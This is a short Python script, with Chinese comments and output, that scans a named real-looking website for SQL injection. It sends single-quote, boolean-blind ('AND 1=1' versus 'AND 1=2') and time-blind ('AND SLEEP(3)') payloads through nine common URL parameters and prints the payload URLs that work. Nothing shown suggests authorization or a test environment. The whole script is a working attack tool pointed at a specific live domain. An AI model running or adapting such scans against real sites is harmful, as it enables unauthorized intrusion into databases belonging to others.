# -*- coding: utf-8 -*-
"""
真实的SQL注入测试 - 测试所有可能的参数
"""
import requests
import time

target = "http://51cg1.com"

# 所有可能的参数
params = ['p', 'id', 'cid', 'uid', 'page', 'cat', 'category', 'post', 'article']

print("="*80)
print("🔍 真实SQL注入测试 - 测试所有参数")
print("="*80)

for param in params:
    print(f"\n{'='*80}")
    print(f"测试参数: {param}")
    print(f"{'='*80}")
    
    # 正常请求
    url_normal = f"{target}/index.php?{param}=1"
    try:
        r_normal = requests.get(url_normal, timeout=5)
        len_normal = len(r_normal.text)
        print(f"正常请求: {len_normal} bytes")
    except:
        print(f"❌ 参数 {param} 无法访问")
        continue
    
    # 测试单引号
    url_quote = f"{target}/index.php?{param}=1'"
    try:
        r_quote = requests.get(url_quote, timeout=5)
        len_quote = len(r_quote.text)
        diff = abs(len_normal - len_quote)
        print(f"单引号测试: {len_quote} bytes (差异: {diff})")
        
        if diff > 100:
            print(f"  🔥 可能存在注入！差异较大")
    except:
        pass
    
    # 测试 AND 1=1 vs AND 1=2
    url_true = f"{target}/index.php?{param}=1 AND 1=1"
    url_false = f"{target}/index.php?{param}=1 AND 1=2"
    
    try:
        r_true = requests.get(url_true, timeout=5)
        r_false = requests.get(url_false, timeout=5)
        
        len_true = len(r_true.text)
        len_false = len(r_false.text)
        diff = abs(len_true - len_false)
        
        print(f"布尔盲注: True={len_true}, False={len_false}, 差异={diff}")
        
        if diff > 100:
            print(f"  🔥🔥🔥 发现布尔盲注！")
            print(f"  可用payload: {target}/index.php?{param}=1 AND 1=1")
    except:
        pass
    
    # 测试时间盲注
    print(f"时间盲注测试...")
    url_sleep = f"{target}/index.php?{param}=1 AND SLEEP(3)"
    
    try:
        start = time.time()
        r_sleep = requests.get(url_sleep, timeout=10)
        elapsed = time.time() - start
        
        print(f"延迟时间: {elapsed:.2f}秒")
        
        if elapsed > 2.5:
            print(f"  🔥🔥🔥 发现时间盲注！")
            print(f"  可用payload: {target}/index.php?{param}=1 AND SLEEP(3)")
    except:
        pass

print("\n" + "="*80)
print("测试完成")
print("="*80)
